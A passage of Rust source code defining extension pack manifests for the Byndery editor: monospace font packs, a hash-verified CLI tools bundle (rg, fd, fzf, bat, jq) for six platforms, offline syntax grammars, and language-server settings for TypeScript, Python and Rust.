                        file: "fonts/JetBrainsMonoNerdFontMono-Regular.ttf".into(),
                        weight: Some(400),
                        style: Some("normal".into()),
                    },
                    PackFontSpec {
                        family: "JetBrainsMono Nerd Font Mono".into(),
                        file: "fonts/JetBrainsMonoNerdFontMono-Bold.ttf".into(),
                        weight: Some(700),
                        style: Some("normal".into()),
                    },
                    PackFontSpec {
                        family: "JetBrainsMono Nerd Font Mono".into(),
                        file: "fonts/JetBrainsMonoNerdFontMono-Italic.ttf".into(),
                        weight: Some(400),
                        style: Some("italic".into()),
                    },
                    PackFontSpec {
                        family: "JetBrainsMono Nerd Font Mono".into(),
                        file: "fonts/JetBrainsMonoNerdFontMono-BoldItalic.ttf".into(),
                        weight: Some(700),
                        style: Some("italic".into()),
                    },
                ]),
                ..Default::default()
            },
            health_check: Some(vec!["fonts/JetBrainsMonoNerdFontMono-Regular.ttf".into()]),
        },
        // 7. maple-mono-nf-cn
        PackManifest {
            id: "maple-mono-nf-cn".into(),
            name: "Maple Mono NF CN".into(),
            version: "7.9.0".into(),
            kind: PackKind::Font,
            summary: "Monospace font with 2:1 CJK/Latin width alignment, ligatures, and Nerd Font symbols.".into(),
            description: "Aligns Chinese, Japanese, and Korean glyphs on a 2:1 grid with Latin characters to keep tables, lists, and box borders aligned.".into(),
            license: "OFL-1.1".into(),
            homepage: "https://font.subf.dev/".into(),
            official: true,
            publisher: Some("Byndery · Maple Font".into()),
            highlights: Some(sv(&[
                "Exact 2:1 CJK-to-Latin width ratio keeps Markdown tables and TUI borders aligned",
                "Includes Regular, Bold, Italic, and Bold Italic styles with italic cursive accents",
                "Built-in programming ligatures and Nerd Font prompt symbols",
                "Designed for bilingual Chinese, Japanese, Korean, and English codebases",
            ])),
            usage_tips: Some(vec![
                tip("Use for bilingual terminals & notes", "Choose `Maple Mono NF CN` in Terminal Defaults or Editor Font for aligned CJK columns.", None, Some("terminal-defaults")),
                tip("Adjust font size & line height", "Line height 1.25–1.35 pairs best with CJK glyphs in dense terminal output.", None, Some("editor-font")),
            ]),
            related_settings: Some(vec![
                rel_setting("Terminal Font", "terminal-defaults", Some("font")),
                rel_setting("Editor Font", "editor-font", None),
            ]),
            runtime_mode: Some("bundled".into()),
            tags: Some(sv(&["Font", "CJK", "Ligatures", "Nerd Font"])),
            platforms: BTreeMap::from([(
                "any".into(),
                PackPlatformSpec {
                    artifacts: vec![gh_release_artifact(GhArtifactSpec {
                        repo: "subframe7536/maple-font",
                        tag: "v7.9",
                        asset: "MapleMono-NF-CN.zip",
                        filename: "MapleMono-NF-CN.zip",
                        sha256: "af913b6322905348b3f50e4397fedc35b3a880db5effcce7969003051dcd3e94",
                        size: 159_498_447,
                        format: PackArchiveFormat::Zip,
                        target_subdir: Some("fonts"),
                    })],
                    post_install_steps: None,
                },
            )]),
            provides: PackProvides {
                fonts: Some(vec![
                    PackFontSpec {
                        family: "Maple Mono NF CN".into(),
                        file: "fonts/MapleMono-NF-CN-Regular.ttf".into(),
                        weight: Some(400),
                        style: Some("normal".into()),
                    },
                    PackFontSpec {
                        family: "Maple Mono NF CN".into(),
                        file: "fonts/MapleMono-NF-CN-Bold.ttf".into(),
                        weight: Some(700),
                        style: Some("normal".into()),
                    },
                    PackFontSpec {
                        family: "Maple Mono NF CN".into(),
                        file: "fonts/MapleMono-NF-CN-Italic.ttf".into(),
                        weight: Some(400),
                        style: Some("italic".into()),
                    },
                    PackFontSpec {
                        family: "Maple Mono NF CN".into(),
                        file: "fonts/MapleMono-NF-CN-BoldItalic.ttf".into(),
                        weight: Some(700),
                        style: Some("italic".into()),
                    },
                ]),
                ..Default::default()
            },
            health_check: Some(vec!["fonts/MapleMono-NF-CN-Regular.ttf".into()]),
        },
        // 8. cli-essentials
        PackManifest {
            id: "cli-essentials".into(),
            name: "CLI Essentials (rg, fd, fzf, bat, jq)".into(),
            version: "2026.12.0".into(),
            kind: PackKind::CliTools,
            summary: "Standalone command-line tools (rg, fd, fzf, bat, jq) installed into packs/bin.".into(),
            description: "Installs verified binaries for ripgrep (rg), fd, fzf, bat, and jq into <local>/packs/bin for terminal sessions.".into(),
            license: "MIT / Apache-2.0".into(),
            homepage: "https://github.com/thd2020/byndery".into(),
            official: true,
            publisher: Some("Byndery · Open Source CLI".into()),
            highlights: Some(sv(&[
                "Bundles ripgrep (rg), fd, fzf, bat, and jq from official SHA-256 verified releases",
                "Automatically prepended to terminal PATH across PowerShell, Zsh, Bash, and CMD",
                "Zero system-wide footprint—uninstalling removes all five binaries cleanly",
                "Native builds for Windows, macOS, and Linux (x64 and ARM64)",
            ])),
            usage_tips: Some(vec![
                tip("Use right away in new tabs", "Open a terminal tab and run `rg`, `fd`, `fzf`, `bat`, or `jq` directly.", Some("Ctrl+T"), Some("terminal-shell")),
                tip("Control PATH injection", "Toggle `Add extension binaries to PATH` in Settings if you prefer your system copies.", None, Some("integrations-mirrors")),
            ]),
            related_settings: Some(vec![
                rel_setting("Shell & PATH", "terminal-shell", None),
                rel_setting("Mirrors & Extensions", "integrations-mirrors", None),
            ]),
            runtime_mode: Some("bundled".into()),
            tags: Some(sv(&["CLI", "Search", "PATH", "Cross-Platform"])),
            platforms: BTreeMap::from([
                (
                    "windows-x64".into(),
                    PackPlatformSpec {
                        artifacts: vec![
                            gh_release_artifact(GhArtifactSpec { repo: "BurntSushi/ripgrep", tag: "16.0.0", asset: "ripgrep-16.0.0-x86_64-pc-windows-msvc.zip", filename: "ripgrep-16.0.0-x86_64-pc-windows-msvc.zip", sha256: "f418ae83e63046a94a7b5f3a44bf3a169f66e689164856ecee02547131c73931", size: 1_782_487, format: PackArchiveFormat::Zip, target_subdir: None }),
                            gh_release_artifact(GhArtifactSpec { repo: "sharkdp/fd", tag: "v10.5.2", asset: "fd-v10.5.2-x86_64-pc-windows-msvc.zip", filename: "fd-v10.5.2-x86_64-pc-windows-msvc.zip", sha256: "7edac75ef96b7e9a01ebb251a21ee86ea365a09adcfb865f1ec3346a906153b6", size: 1_564_536, format: PackArchiveFormat::Zip, target_subdir: None }),
                            gh_release_artifact(GhArtifactSpec { repo: "junegunn/fzf", tag: "v0.75.0", asset: "fzf-0.75.0-windows_amd64.zip", filename: "fzf-0.75.0-windows_amd64.zip", sha256: "e3fb809d48094bea7f9f4df03b2fea33ae6e28a6cd32fdad9970cd79e1103901", size: 2_546_105, format: PackArchiveFormat::Zip, target_subdir: None }),
                            gh_release_artifact(GhArtifactSpec { repo: "sharkdp/bat", tag: "v0.27.0", asset: "bat-v0.27.0-x86_64-pc-windows-msvc.zip", filename: "bat-v0.27.0-x86_64-pc-windows-msvc.zip", sha256: "3c0b0a9765bd4679de82a1f2772c522025eea5a1de5f7b97c6fa119c25721b1b", size: 4_014_447, format: PackArchiveFormat::Zip, target_subdir: None }),
                            gh_release_artifact(GhArtifactSpec { repo: "jqlang/jq", tag: "jq-1.8.2", asset: "jq-windows-amd64.exe", filename: "jq.exe", sha256: "a6fc67fedaf9128a3309a1e2ebb8b986aeccf70122ee46d2cb4849e423f0c627", size: 1_035_264, format: PackArchiveFormat::Raw, target_subdir: Some("bin") }),
                        ],
                        post_install_steps: None,
                    },
                ),
                (
                    "windows-arm64".into(),
                    PackPlatformSpec {
                        artifacts: vec![
                            gh_release_artifact(GhArtifactSpec { repo: "BurntSushi/ripgrep", tag: "16.0.0", asset: "ripgrep-16.0.0-aarch64-pc-windows-msvc.zip", filename: "ripgrep-16.0.0-aarch64-pc-windows-msvc.zip", sha256: "3302ede09745d33ca2b287bf3c6434c54cb35c3b408a7d3a265939961add5a1a", size: 1_672_586, format: PackArchiveFormat::Zip, target_subdir: None }),
                            gh_release_artifact(GhArtifactSpec { repo: "sharkdp/fd", tag: "v10.5.2", asset: "fd-v10.5.2-aarch64-pc-windows-msvc.zip", filename: "fd-v10.5.2-aarch64-pc-windows-msvc.zip", sha256: "0ee570ad513e6e1909642dbd79bf7177cf3457652e912c27726582c0f49df86e", size: 1_388_549, format: PackArchiveFormat::Zip, target_subdir: None }),
                            gh_release_artifact(GhArtifactSpec { repo: "junegunn/fzf", tag: "v0.75.0", asset: "fzf-0.75.0-windows_arm64.zip", filename: "fzf-0.75.0-windows_arm64.zip", sha256: "56c9465827208bdfb7b8dfee56fdd6a7e5932ff0341a659350a908da885ebdca", size: 2_294_775, format: PackArchiveFormat::Zip, target_subdir: None }),
                            gh_release_artifact(GhArtifactSpec { repo: "sharkdp/bat", tag: "v0.27.0", asset: "bat-v0.27.0-aarch64-pc-windows-msvc.zip", filename: "bat-v0.27.0-aarch64-pc-windows-msvc.zip", sha256: "6ff99417cb09e0a269eeba854d80972663a9a0aaed29673b47201c142e6774f9", size: 3_828_480, format: PackArchiveFormat::Zip, target_subdir: None }),
                            gh_release_artifact(GhArtifactSpec { repo: "jqlang/jq", tag: "jq-1.8.2", asset: "jq-windows-arm64.exe", filename: "jq.exe", sha256: "083b5377392bc57cf27052b6d20a2d927770683bca844632901ff38b4b7b0ac7", size: 973_312, format: PackArchiveFormat::Raw, target_subdir: Some("bin") }),
                        ],
                        post_install_steps: None,
                    },
                ),
                (
                    "macos-arm64".into(),
                    PackPlatformSpec {
                        artifacts: vec![
                            gh_release_artifact(GhArtifactSpec { repo: "BurntSushi/ripgrep", tag: "16.0.0", asset: "ripgrep-16.0.0-aarch64-apple-darwin.tar.gz", filename: "ripgrep-16.0.0-aarch64-apple-darwin.tar.gz", sha256: "5a145656d5067144001bfce6648767fd3254599aa736f1ffdb7fb907760b8ca1", size: 1_750_703, format: PackArchiveFormat::TarGz, target_subdir: None }),
                            gh_release_artifact(GhArtifactSpec { repo: "sharkdp/fd", tag: "v10.5.2", asset: "fd-v10.5.2-aarch64-apple-darwin.tar.gz", filename: "fd-v10.5.2-aarch64-apple-darwin.tar.gz", sha256: "81bf98a16d3d7230e4a9123fcede243d71ea31a577113476ed43f1cdf4773162", size: 1_349_389, format: PackArchiveFormat::TarGz, target_subdir: None }),
                            gh_release_artifact(GhArtifactSpec { repo: "junegunn/fzf", tag: "v0.75.0", asset: "fzf-0.75.0-darwin_arm64.tar.gz", filename: "fzf-0.75.0-darwin_arm64.tar.gz", sha256: "1e76698eb481436e42119bea6aa6e2bd9552ff090789d769c286e3c3a4e0ded6", size: 2_157_108, format: PackArchiveFormat::TarGz, target_subdir: None }),
                            gh_release_artifact(GhArtifactSpec { repo: "sharkdp/bat", tag: "v0.27.0", asset: "bat-v0.27.0-aarch64-apple-darwin.tar.gz", filename: "bat-v0.27.0-aarch64-apple-darwin.tar.gz", sha256: "3bd50d70e1a2c52c57b4ffaaee3113595ec970604bf1b4e2e0992e3e1752c23b", size: 3_720_532, format: PackArchiveFormat::TarGz, target_subdir: None }),
                            gh_release_artifact(GhArtifactSpec { repo: "jqlang/jq", tag: "jq-1.8.2", asset: "jq-macos-arm64", filename: "jq", sha256: "2d75340ba57a4b4b4c8708a21c2dc8e958a48aaa8bba13b27f77f6e4c0eca07e", size: 841_504, format: PackArchiveFormat::Raw, target_subdir: Some("bin") }),
                        ],
                        post_install_steps: None,
                    },
                ),
                (
                    "macos-x64".into(),
                    PackPlatformSpec {
                        artifacts: vec![
                            gh_release_artifact(GhArtifactSpec { repo: "BurntSushi/ripgrep", tag: "16.0.0", asset: "ripgrep-16.0.0-x86_64-apple-darwin.tar.gz", filename: "ripgrep-16.0.0-x86_64-apple-darwin.tar.gz", sha256: "aa9183b0e0bfac03c5818895ad18b75001c402d230063898abfe5a58cd413caa", size: 1_855_282, format: PackArchiveFormat::TarGz, target_subdir: None }),
                            gh_release_artifact(GhArtifactSpec { repo: "sharkdp/fd", tag: "v10.5.2", asset: "fd-v10.5.2-x86_64-apple-darwin.tar.gz", filename: "fd-v10.5.2-x86_64-apple-darwin.tar.gz", sha256: "0f02e6000a8c896cd254cf4dccc7da1e604e77a32c6783609eed5e4cb07785e3", size: 1_453_160, format: PackArchiveFormat::TarGz, target_subdir: None }),
                            gh_release_artifact(GhArtifactSpec { repo: "junegunn/fzf", tag: "v0.75.0", asset: "fzf-0.75.0-darwin_amd64.tar.gz", filename: "fzf-0.75.0-darwin_amd64.tar.gz", sha256: "8fa67fa874468b8e73ecad2df82cc110026f45d10605128aaac6b191262d2844", size: 2_364_718, format: PackArchiveFormat::TarGz, target_subdir: None }),
                            gh_release_artifact(GhArtifactSpec { repo: "sharkdp/bat", tag: "v0.27.0", asset: "bat-v0.27.0-x86_64-apple-darwin.tar.gz", filename: "bat-v0.27.0-x86_64-apple-darwin.tar.gz", sha256: "29029a4aaecef1ec873aa319047bf70803026bd3eaff664011fff650f73355f9", size: 3_875_446, format: PackArchiveFormat::TarGz, target_subdir: None }),
                            gh_release_artifact(GhArtifactSpec { repo: "jqlang/jq", tag: "jq-1.8.2", asset: "jq-macos-amd64", filename: "jq", sha256: "e94b266e3c26690550006abe63152b782280f4e14374accdf04cbde844f00bc0", size: 871_768, format: PackArchiveFormat::Raw, target_subdir: Some("bin") }),
                        ],
                        post_install_steps: None,
                    },
                ),
                (
                    "linux-x64".into(),
                    PackPlatformSpec {
                        artifacts: vec![
                            gh_release_artifact(GhArtifactSpec { repo: "BurntSushi/ripgrep", tag: "16.0.0", asset: "ripgrep-16.0.0-x86_64-unknown-linux-musl.tar.gz", filename: "ripgrep-16.0.0-x86_64-unknown-linux-musl.tar.gz", sha256: "54268ab4643c00a290a29b0086066d64b3f56236dd805ec64629a86f9bd29fd0", size: 2_230_229, format: PackArchiveFormat::TarGz, target_subdir: None }),
                            gh_release_artifact(GhArtifactSpec { repo: "sharkdp/fd", tag: "v10.5.2", asset: "fd-v10.5.2-x86_64-unknown-linux-musl.tar.gz", filename: "fd-v10.5.2-x86_64-unknown-linux-musl.tar.gz", sha256: "7e2d07fa2b8807642aaec67b7e2972a9fbe4db26fcb340a7372392db42b26694", size: 1_798_931, format: PackArchiveFormat::TarGz, target_subdir: None }),
                            gh_release_artifact(GhArtifactSpec { repo: "junegunn/fzf", tag: "v0.75.0", asset: "fzf-0.75.0-linux_amd64.tar.gz", filename: "fzf-0.75.0-linux_amd64.tar.gz", sha256: "0d6640f83582d991cf429754baad64b07e3a4e439a6019670f4b91da1314141c", size: 2_294_235, format: PackArchiveFormat::TarGz, target_subdir: None }),
                            gh_release_artifact(GhArtifactSpec { repo: "sharkdp/bat", tag: "v0.27.0", asset: "bat-v0.27.0-x86_64-unknown-linux-musl.tar.gz", filename: "bat-v0.27.0-x86_64-unknown-linux-musl.tar.gz", sha256: "350b244087c555d316f82c3c2ee45e3273b4dac2530890be892452eb8aa3d22c", size: 4_053_773, format: PackArchiveFormat::TarGz, target_subdir: None }),
                            gh_release_artifact(GhArtifactSpec { repo: "jqlang/jq", tag: "jq-1.8.2", asset: "jq-linux-amd64", filename: "jq", sha256: "b1c22172dd303f3be49e935aa56aa48a8b7a46e0bc838b4997d3bb451495870f", size: 2_267_912, format: PackArchiveFormat::Raw, target_subdir: Some("bin") }),
                        ],
                        post_install_steps: None,
                    },
                ),
                (
                    "linux-arm64".into(),
                    PackPlatformSpec {
                        artifacts: vec![
                            gh_release_artifact(GhArtifactSpec { repo: "BurntSushi/ripgrep", tag: "16.0.0", asset: "ripgrep-16.0.0-aarch64-unknown-linux-musl.tar.gz", filename: "ripgrep-16.0.0-aarch64-unknown-linux-musl.tar.gz", sha256: "374f1886be881e8e8683d7107278f7af1b6017fda75eb97de71f5783f42b0110", size: 1_988_157, format: PackArchiveFormat::TarGz, target_subdir: None }),
                            gh_release_artifact(GhArtifactSpec { repo: "sharkdp/fd", tag: "v10.5.2", asset: "fd-v10.5.2-aarch64-unknown-linux-musl.tar.gz", filename: "fd-v10.5.2-aarch64-unknown-linux-musl.tar.gz", sha256: "63ea52cb31586e6d98efa2f06d73d542f16c7d0c4af0f07b579aaf9714cf907a", size: 1_643_779, format: PackArchiveFormat::TarGz, target_subdir: None }),
                            gh_release_artifact(GhArtifactSpec { repo: "junegunn/fzf", tag: "v0.75.0", asset: "fzf-0.75.0-linux_arm64.tar.gz", filename: "fzf-0.75.0-linux_arm64.tar.gz", sha256: "bd0717badb6a5620387e014bb94209aac4d9eab6ab77b5348eabb0833aeb4d59", size: 2_080_077, format: PackArchiveFormat::TarGz, target_subdir: None }),
                            gh_release_artifact(GhArtifactSpec { repo: "sharkdp/bat", tag: "v0.27.0", asset: "bat-v0.27.0-aarch64-unknown-linux-musl.tar.gz", filename: "bat-v0.27.0-aarch64-unknown-linux-musl.tar.gz", sha256: "4a071fc6bcf3cd6eca70981b172cf0f0e25ba8caa286daddaf4303576172f9bd", size: 3_826_547, format: PackArchiveFormat::TarGz, target_subdir: None }),
                            gh_release_artifact(GhArtifactSpec { repo: "jqlang/jq", tag: "jq-1.8.2", asset: "jq-linux-arm64", filename: "jq", sha256: "8b85c817833814ddca00a144c33705546355afccf0cf39b188f3cdb48b852309", size: 1_797_688, format: PackArchiveFormat::Raw, target_subdir: Some("bin") }),
                        ],
                        post_install_steps: None,
                    },
                ),
            ]),
            provides: PackProvides {
                bins: Some(vec!["rg".into(), "fd".into(), "fzf".into(), "bat".into(), "jq".into()]),
                ..Default::default()
            },
            health_check: Some(vec![
                "bin/rg".into(),
                "bin/fd".into(),
                "bin/fzf".into(),
                "bin/bat".into(),
                "bin/jq".into(),
            ]),
        },
        // 9. lang-systems-infra
        PackManifest {
            id: "lang-systems-infra".into(),
            name: "Systems & Infrastructure Grammars".into(),
            version: "1.0.0".into(),
            kind: PackKind::Language,
            summary: "Declarative syntax grammars for Zig, Nix, HCL/Terraform, Justfile, CUE, and Starlark/Bazel.".into(),
            description: "Installs compact offline declarative syntax grammars for Zig, Nix, HCL/Terraform, Justfile, CUE, and Starlark/Bazel into your local extensions directory without bloating the core editor.".into(),
            license: "MIT".into(),
            homepage: "https://github.com/thd2020/byndery".into(),
            official: true,
            publisher: Some("Byndery · Language Grammars".into()),
            highlights: Some(sv(&[
                "Instant offline syntax highlighting for Zig, Nix, and HCL / Terraform files",
                "Includes Justfile, CUE, and Starlark / Bazel (BUILD, WORKSPACE, MODULE.bazel)",
                "Pure declarative JSON grammars with zero external downloads or runtime code",
                "Activates immediately on matching extensions and filenames",
            ])),
            usage_tips: Some(vec![
                tip("Open matching files directly", "Syntax highlighting activates as soon as you open `.zig`, `.nix`, `.tf`, `Justfile`, `.cue`, or `.bzl` files.", None, Some("editor-intelligence")),
                tip("Navigate symbols quickly", "Use workspace search and symbol lookup alongside declarative highlighting.", Some("Ctrl+Shift+O"), None),
            ]),
            related_settings: Some(vec![
                rel_setting("Editor Intelligence", "editor-intelligence", None),
                rel_setting("Editor Font", "editor-font", None),
            ]),
            runtime_mode: Some("offline-config".into()),
            tags: Some(sv(&["Grammars", "Offline", "Systems", "DevOps"])),
            platforms: offline_language_platforms(),
            provides: PackProvides {
                grammars: Some(vec![
                    PackGrammarSpec {
                        id: "zig".into(),
                        name: "Zig".into(),
                        extensions: vec!["zig".into()],
                        filenames: None,
                        aliases: Some(vec!["ziglang".into()]),
                        grammar_file: "grammars/zig.json".into(),
                    },
                    PackGrammarSpec {
                        id: "nix".into(),
                        name: "Nix".into(),
                        extensions: vec!["nix".into()],
                        filenames: None,
                        aliases: Some(vec!["nixos".into()]),
                        grammar_file: "grammars/nix.json".into(),
                    },
                    PackGrammarSpec {
                        id: "hcl".into(),
                        name: "HCL / Terraform".into(),
                        extensions: vec!["tf".into(), "tfvars".into(), "hcl".into()],
                        filenames: None,
                        aliases: Some(vec!["terraform".into(), "tf".into()]),
                        grammar_file: "grammars/hcl.json".into(),
                    },
                    PackGrammarSpec {
                        id: "just".into(),
                        name: "Justfile".into(),
                        extensions: vec!["just".into()],
                        filenames: Some(vec!["justfile".into(), "Justfile".into(), ".justfile".into()]),
                        aliases: Some(vec!["justfile".into()]),
                        grammar_file: "grammars/just.json".into(),
                    },
                    PackGrammarSpec {
                        id: "cue".into(),
                        name: "CUE".into(),
                        extensions: vec!["cue".into()],
                        filenames: None,
                        aliases: Some(vec!["cuelang".into()]),
                        grammar_file: "grammars/cue.json".into(),
                    },
                    PackGrammarSpec {
                        id: "starlark".into(),
                        name: "Starlark / Bazel".into(),
                        extensions: vec!["bzl".into(), "bazel".into()],
                        filenames: Some(vec![
                            "BUILD".into(),
                            "BUILD.bazel".into(),
                            "WORKSPACE".into(),
                            "WORKSPACE.bazel".into(),
                            "MODULE.bazel".into(),
                        ]),
                        aliases: Some(vec!["bazel".into(), "bzl".into()]),
                        grammar_file: "grammars/starlark.json".into(),
                    },
                ]),
                ..Default::default()
            },
            health_check: Some(vec![
                "grammars/zig.json".into(),
                "grammars/nix.json".into(),
                "grammars/hcl.json".into(),
                "grammars/just.json".into(),
                "grammars/cue.json".into(),
                "grammars/starlark.json".into(),
            ]),
        },
        // 10. lang-domain-dsl
        PackManifest {
            id: "lang-domain-dsl".into(),
            name: "Domain & Scientific Grammars".into(),
            version: "1.0.0".into(),
            kind: PackKind::Language,
            summary: "Declarative syntax grammars for Typst, GraphQL, Prisma, Protocol Buffers, Solidity, and WGSL/GLSL shaders.".into(),
            description: "Installs compact offline declarative syntax grammars for Typst, GraphQL, Prisma, Protocol Buffers, Solidity, and WGSL/GLSL shaders into your local extensions directory.".into(),
            license: "MIT".into(),
            homepage: "https://github.com/thd2020/byndery".into(),
            official: true,
            publisher: Some("Byndery · Language Grammars".into()),
            highlights: Some(sv(&[
                "Instant offline syntax highlighting for Typst, GraphQL, and Prisma schemas",
                "Covers Protocol Buffers (.proto), Solidity (.sol), and WGSL/GLSL shaders",
                "Materialized locally with zero network download or background daemon",
                "Fast declarative tokenizer keeps large schema and shader files responsive",
            ])),
            usage_tips: Some(vec![
                tip("Open schema & shader files", "Highlighting applies immediately to `.typ`, `.graphql`, `.prisma`, `.proto`, `.sol`, and `.wgsl` files.", None, Some("editor-intelligence")),
                tip("Jump between definitions", "Use Find in Workspace to cross-reference types across `.proto` and `.graphql` files.", None, None),
            ]),
            related_settings: Some(vec![
                rel_setting("Editor Intelligence", "editor-intelligence", None),
                rel_setting("Editor Font", "editor-font", None),
            ]),
            runtime_mode: Some("offline-config".into()),
            tags: Some(sv(&["Grammars", "Offline", "Shaders", "Schema"])),
            platforms: offline_language_platforms(),
            provides: PackProvides {
                grammars: Some(vec![
                    PackGrammarSpec {
                        id: "typst".into(),
                        name: "Typst".into(),
                        extensions: vec!["typ".into()],
                        filenames: None,
                        aliases: Some(vec!["typ".into()]),
                        grammar_file: "grammars/typst.json".into(),
                    },
                    PackGrammarSpec {
                        id: "graphql".into(),
                        name: "GraphQL".into(),
                        extensions: vec!["graphql".into(), "gql".into()],
                        filenames: None,
                        aliases: Some(vec!["gql".into()]),
                        grammar_file: "grammars/graphql.json".into(),
                    },
                    PackGrammarSpec {
                        id: "prisma".into(),
                        name: "Prisma".into(),
                        extensions: vec!["prisma".into()],
                        filenames: None,
                        aliases: None,
                        grammar_file: "grammars/prisma.json".into(),
                    },
                    PackGrammarSpec {
                        id: "protobuf".into(),
                        name: "Protocol Buffers".into(),
                        extensions: vec!["proto".into()],
                        filenames: None,
                        aliases: Some(vec!["proto".into(), "proto3".into()]),
                        grammar_file: "grammars/protobuf.json".into(),
                    },
                    PackGrammarSpec {
                        id: "solidity".into(),
                        name: "Solidity".into(),
                        extensions: vec!["sol".into()],
                        filenames: None,
                        aliases: Some(vec!["sol".into()]),
                        grammar_file: "grammars/solidity.json".into(),
                    },
                    PackGrammarSpec {
                        id: "wgsl".into(),
                        name: "WGSL / GLSL Shaders".into(),
                        extensions: vec!["wgsl".into(), "glsl".into(), "vert".into(), "frag".into()],
                        filenames: None,
                        aliases: Some(vec!["glsl".into(), "shader".into()]),
                        grammar_file: "grammars/wgsl.json".into(),
                    },
                ]),
                ..Default::default()
            },
            health_check: Some(vec![
                "grammars/typst.json".into(),
                "grammars/graphql.json".into(),
                "grammars/prisma.json".into(),
                "grammars/protobuf.json".into(),
                "grammars/solidity.json".into(),
                "grammars/wgsl.json".into(),
            ]),
        },
        // 11. lang-typescript
        PackManifest {
            id: "lang-typescript".into(),
            name: "TypeScript & JavaScript Intelligence".into(),
            version: "1.0.0".into(),
            kind: PackKind::Language,
            summary: "Cross-file type checking, hover documentation, completions, and go-to-definition via typescript-language-server.".into(),
            description: "Connects Byndery over stdio JSON-RPC to typescript-language-server for multi-file TypeScript and JavaScript symbol resolution, diagnostics, hover types, and document outlines.".into(),
            license: "Apache-2.0".into(),
            homepage: "https://github.com/typescript-language-server/typescript-language-server".into(),
            official: true,
            publisher: Some("Byndery · TypeScript".into()),
            highlights: Some(sv(&[
                "Cross-file TypeScript and JavaScript type checking and live diagnostics",
                "Hover type signatures, parameter signature help, and context-aware completions",
                "Go to Definition, Find References, and Workspace Rename across modules",
                "Auto-detects tsconfig.json, jsconfig.json, and package.json workspace roots",
            ])),
            usage_tips: Some(vec![
                tip("Navigate & refactor symbols", "Press F12 for Go to Definition, Shift+F12 for References, and F2 to rename across files.", Some("F12"), Some("editor-intelligence")),
                tip("Cycle type diagnostics", "Press F8 to jump to the next error or warning once `typescript-language-server` is installed.", Some("F8"), None),
            ]),
            related_settings: Some(vec![
                rel_setting("Editor Intelligence & LSP", "editor-intelligence", None),
            ]),
            runtime_mode: Some("external-binary".into()),
            tags: Some(sv(&["LSP", "TypeScript", "JavaScript", "Diagnostics"])),
            platforms: offline_language_platforms(),
            provides: PackProvides {
                lsp: Some(vec![PackLspSpec {
                    id: "typescript-language-server".into(),
                    name: "TypeScript Language Server".into(),
                    command: "typescript-language-server".into(),
                    args: vec!["--stdio".into()],
                    language_ids: vec![
                        "typescript".into(),
                        "javascript".into(),
                        "typescriptreact".into(),
                        "javascriptreact".into(),
                    ],
                    extensions: vec![
                        "ts".into(),
                        "tsx".into(),
                        "js".into(),
                        "jsx".into(),
                        "mjs".into(),
                        "cjs".into(),
                    ],
                    root_markers: vec![
                        "tsconfig.json".into(),
                        "jsconfig.json".into(),
                        "package.json".into(),
                    ],
                    install_command: Some("npm install -g typescript-language-server typescript".into()),
                    homepage: Some("https://github.com/typescript-language-server/typescript-language-server".into()),
                }]),
                ..Default::default()
            },
            health_check: Some(vec![LSP_CONFIG_FILE.into()]),
        },
        // 12. lang-python
        PackManifest {
            id: "lang-python".into(),
            name: "Python Intelligence (Pyright & Ruff)".into(),
            version: "1.0.0".into(),
            kind: PackKind::Language,
            summary: "Static type checking, hover, completions, and fast linting for Python via Pyright and Ruff.".into(),
            description: "Connects Byndery over stdio JSON-RPC to pyright-langserver for Python type analysis and go-to-definition alongside Ruff's native LSP server for rapid lint diagnostics.".into(),
            license: "MIT".into(),
            homepage: "https://github.com/microsoft/pyright".into(),
            official: true,
            publisher: Some("Byndery · Pyright & Ruff".into()),
            highlights: Some(sv(&[
                "Static type checking, hover signatures, and completions via Pyright",
                "Instant lint and style diagnostics powered by Ruff's native LSP server",
                "Cross-module Go to Definition, Find References, and Workspace Rename",
                "Recognizes pyproject.toml, pyrightconfig.json, ruff.toml, and setup.py roots",
            ])),
            usage_tips: Some(vec![
                tip("Inspect types & jump to definitions", "Hover for Pyright type signatures, press F12 to jump to definitions, or F2 to rename.", Some("F12"), Some("editor-intelligence")),
                tip("Step through Ruff & Pyright warnings", "Press F8 to jump across diagnostics after installing `pyright` and `ruff`.", Some("F8"), None),
            ]),
            related_settings: Some(vec![
                rel_setting("Editor Intelligence & LSP", "editor-intelligence", None),
            ]),
            runtime_mode: Some("external-binary".into()),
            tags: Some(sv(&["LSP", "Python", "Type Check", "Linter"])),
            platforms: offline_language_platforms(),
            provides: PackProvides {
                lsp: Some(vec![
                    PackLspSpec {
                        id: "pyright".into(),
                        name: "Pyright Language Server".into(),
                        command: "pyright-langserver".into(),
                        args: vec!["--stdio".into()],
                        language_ids: vec!["python".into()],
                        extensions: vec!["py".into(), "pyi".into()],
                        root_markers: vec![
                            "pyproject.toml".into(),
                            "pyrightconfig.json".into(),
                            "setup.py".into(),
                        ],
                        install_command: Some("npm install -g pyright".into()),
                        homepage: Some("https://github.com/microsoft/pyright".into()),
                    },
                    PackLspSpec {
                        id: "ruff".into(),
                        name: "Ruff Language Server".into(),
                        command: "ruff".into(),
                        args: vec!["server".into()],
                        language_ids: vec!["python".into()],
                        extensions: vec!["py".into(), "pyi".into()],
                        root_markers: vec![
                            "pyproject.toml".into(),
                            "ruff.toml".into(),
                            ".ruff.toml".into(),
                        ],
                        install_command: Some("uv tool install ruff".into()),
                        homepage: Some("https://docs.astral.sh/ruff/".into()),
                    },
                ]),
                ..Default::default()
            },
            health_check: Some(vec![LSP_CONFIG_FILE.into()]),
        },
        // 13. lang-rust
        PackManifest {
            id: "lang-rust".into(),
            name: "Rust Intelligence (rust-analyzer)".into(),
            version: "1.0.0".into(),
            kind: PackKind::Language,
            summary: "Macro expansion, borrow and type checking, hover types, completions, and go-to-definition for Rust.".into(),
            description: "Connects Byndery over stdio JSON-RPC to rust-analyzer for full Cargo workspace intelligence, semantic diagnostics, hover docs, and symbol navigation.".into(),
            license: "MIT / Apache-2.0".into(),
            homepage: "https://rust-analyzer.github.io/".into(),
            official: true,
            publisher: Some("Byndery · rust-analyzer".into()),
            highlights: Some(sv(&[
                "Full Cargo workspace analysis, macro expansion, and trait resolution",
                "Semantic borrow-checker and type diagnostics directly in the editor gutter",
                "Rich hover docs, signature help, and completions for Rust crates",
                "Cross-crate Go to Definition, Find References, and Workspace Rename",
            ])),
            usage_tips: Some(vec![
                tip("Navigate traits & structs", "Press F12 to jump into definitions, Shift+F12 for references, and F2 to rename safely.", Some("F12"), Some("editor-intelligence")),
                tip("Ensure rust-analyzer is installed", "Run `rustup component add rust-analyzer` if the binary is not yet on your PATH.", None, None),
            ]),
            related_settings: Some(vec![
                rel_setting("Editor Intelligence & LSP", "editor-intelligence", None),
            ]),
